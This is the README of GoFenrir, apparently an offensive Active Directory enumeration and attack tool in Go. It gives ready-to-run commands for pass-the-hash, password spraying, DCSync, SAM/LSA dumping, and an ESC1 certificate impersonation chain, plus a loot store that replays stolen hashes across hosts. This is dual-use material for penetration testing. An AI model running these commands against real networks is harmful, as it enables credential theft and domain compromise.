<p align="center">
  <img src="assets/logo.png" alt="GoFenrir logo" width="200"/>
</p>

<h1 align="center">GoFenrir</h1>

<p align="center">
  A single-binary Active Directory enumeration and attack framework, written in Go.
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Go-1.26-00ADD8?logo=go&logoColor=white" alt="Go 1.26"/>
  <img src="https://img.shields.io/badge/backend-Manticore-444" alt="Manticore backend"/>
  <img src="https://img.shields.io/badge/protocols-LDAP%20%7C%20SMB%20%7C%20Kerberos-444" alt="Protocols"/>
</p>

## About

GoFenrir (`gf`) is an offensive AD toolkit in the spirit of [NetExec](https://github.com/Pennyw0rth/NetExec). Where NetExec drives Impacket from Python, GoFenrir drives [TheManticoreProject/Manticore](https://github.com/TheManticoreProject/Manticore) from Go: one static binary, no Python, no interpreter on the target side of your toolchain.

It ships with a companion console, `gfdb`, that turns everything a run discovers into a reusable loot database.

## Protocols

| Protocol | Notes |
|----------|-------|
| LDAP / LDAPS | Full enumeration and attack surface |
| SMB v1/v2/v3 | Auto-negotiated (legacy SMB1 through modern SMB3) |
| Kerberos | Native: password / hash / AES / ccache / keytab / PKINIT, Kerberoast, AS-REP roast, DCSync, ticket forging |

The protocol set grows with Manticore.

## Installation

Both binaries, straight from the module path:

```bash
go install github.com/0xbbuddha/GoFenrir/cmd/gf@latest
go install github.com/0xbbuddha/GoFenrir/cmd/gfdb@latest
```

From source:

```bash
git clone https://github.com/0xbbuddha/GoFenrir
cd GoFenrir
go build -o gf   ./cmd/gf
go build -o gfdb ./cmd/gfdb
```

## Quick start

The target is positional (one host, a range, a CIDR, a hostname, or `@file`), exactly like NetExec. `-t/--target` still works if you prefer it.

```bash
# who answers, and are my creds valid?
gf smb  10.1.10.11 -u Administrator -p 'Passw0rd!'
gf ldap 10.1.10.0/24 -u jon.snow -p 'iknownothing'

# pass-the-hash, pass-the-ticket
gf smb  dc01.corp.local -u Administrator -H :<nthash>
gf smb  dc01.corp.local -u Administrator -k          # uses $KRB5CCNAME

# the domain is auto-detected from the DC when you omit -d
gf ldap 10.1.10.11 -u jon.snow -p 'iknownothing' --users
```

## Features

**Authentication.** Password, NT hash (pass-the-hash), AES key, Kerberos ccache / kirbi / keytab (pass-the-ticket), and certificate (PKINIT). Local-SAM auth with `--local-auth`. Reuse a stored secret with `--from-db`.

**LDAP enumeration.** Users, computers, groups, domain controllers, domain info, password policy and PSOs, trusts, GPOs, OUs, privileged groups, domain admins, `adminCount` objects, machine account quota, weak-UAC accounts, and dangerous ACEs.

**LDAP attacks.** Kerberoast and AS-REP roast (with hash export), DCSync, LAPS and gMSA secrets, shadow credentials (read and write), delegation abuse (constrained, unconstrained, RBCD, S4U), AD CS enumeration with ESC detection, and ticket forging (golden, silver, diamond, sapphire).

**SMB enumeration.** Shares with read/write probing, sessions, logged-on users, local groups, RID brute force, server info, services, RPC endpoints, LSA settings, autologon, null session, and AV discovery.

**SMB credential dumping.** `--sam`, `--lsa`, or both with `--secrets`, plus GPP passwords from SYSVOL. Command execution (`--exec`), share spidering (`--spider`), file transfer (`--get-file` / `--put-file`), authentication coercion, Zerologon check, and AD CS certificate requests (`--req-cert`).

**Modules.** Run with `-M <name>` (list them with `-L`). `gf smb <dc> -M timeroast` collects crackable computer-account hashes over SNTP with no credentials (`hashcat -m 31300`); tune with `--rids`, `--rids-out`, `--old-pwd`.

**Password spraying.** `--password-spray` tests credentials without enumerating. Pair user and password files line by line with `--no-bruteforce`, keep going after a hit with `--continue-on-success`, stop short of lockout with `--lockout-threshold`, show only hits with `--only-success`, and write valid pairs out with `--out-valid`.

Every flag is documented in the built-in help:

```bash
gf ldap --help
gf smb  --help
```

## Loot store (gfdb)

Each run records what it finds (hosts, valid credentials, local-admin relations, shares) into a SQLite database at `~/.gofenrir/<workspace>/store.db`. Choose a workspace with `--workspace <name>` (default `default`), or turn the store off with `--no-db`.

Browse it with `gfdb`:

```bash
gfdb summary          # counts and store path
gfdb hosts            # IP, name, domain, OS, signing
gfdb creds            # domain, username, secret, type, and which hosts it owns
gfdb hashes           # NT hashes as user:nthash, ready for hashcat -m 1000 --username
gfdb admins           # which credential is local admin on which host
gfdb shares           # shares discovered, with access
gfdb export           # the whole store as JSON, for other tooling
gfdb workspaces       # workspaces that have a store (current one marked)
gfdb hosts <filter>   # any table takes an optional substring filter
gfdb -w <name> ...    # read a non-default workspace
```

Because the store is just SQLite, any other tool can read it directly.

## Workflows

**Dump, store, reuse, pivot.** Captured credentials (from SAM/LSA, DCSync, LAPS, gMSA, GPP, or a plain login) are reusable with `--from-db`: pass `-u <user>` and no secret, and gf pulls that user's stored hash or password. Combine it with `--targets-from-db` to sweep every host already in the store, with nothing on the command line.

```bash
gf ldap dc01.corp.local -u eddard.stark -p ... --dcsync=all   # dump domain hashes into the store
gf smb  dc01.corp.local -u Administrator --from-db            # pass-the-hash with the stored NT hash
gf smb  -u Administrator --from-db --targets-from-db          # replay it across every known host
```

**AD CS (ESC1) end to end.**

```bash
# 1. find vulnerable templates and the CA name
gf ldap 10.1.10.11 -u user -p pass --adcs

# 2. request a cert for the ESC1 template, impersonating a target via the SAN UPN
gf smb 10.1.10.11 -u user -p pass --req-cert --ca corp-CA \
   --template ESC1 --alt-upn administrator@corp.local
#    writes administrator.crt / administrator.key

# 3. authenticate as that user with the certificate (PKINIT)
gf ldap 10.1.10.11 -u administrator --cert administrator.crt --key administrator.key --users
```

## Built with

- [Go](https://go.dev)
- [TheManticoreProject/Manticore](https://github.com/TheManticoreProject/Manticore)
- [Cobra](https://github.com/spf13/cobra)

## Contributors

Thanks to everyone who has contributed to GoFenrir.

<a href="https://github.com/0xbbuddha/GoFenrir/graphs/contributors">
  <img src="https://contrib.rocks/image?repo=0xbbuddha/GoFenrir" alt="GoFenrir contributors"/>
</a>

Contributions are welcome: open an issue or a pull request.
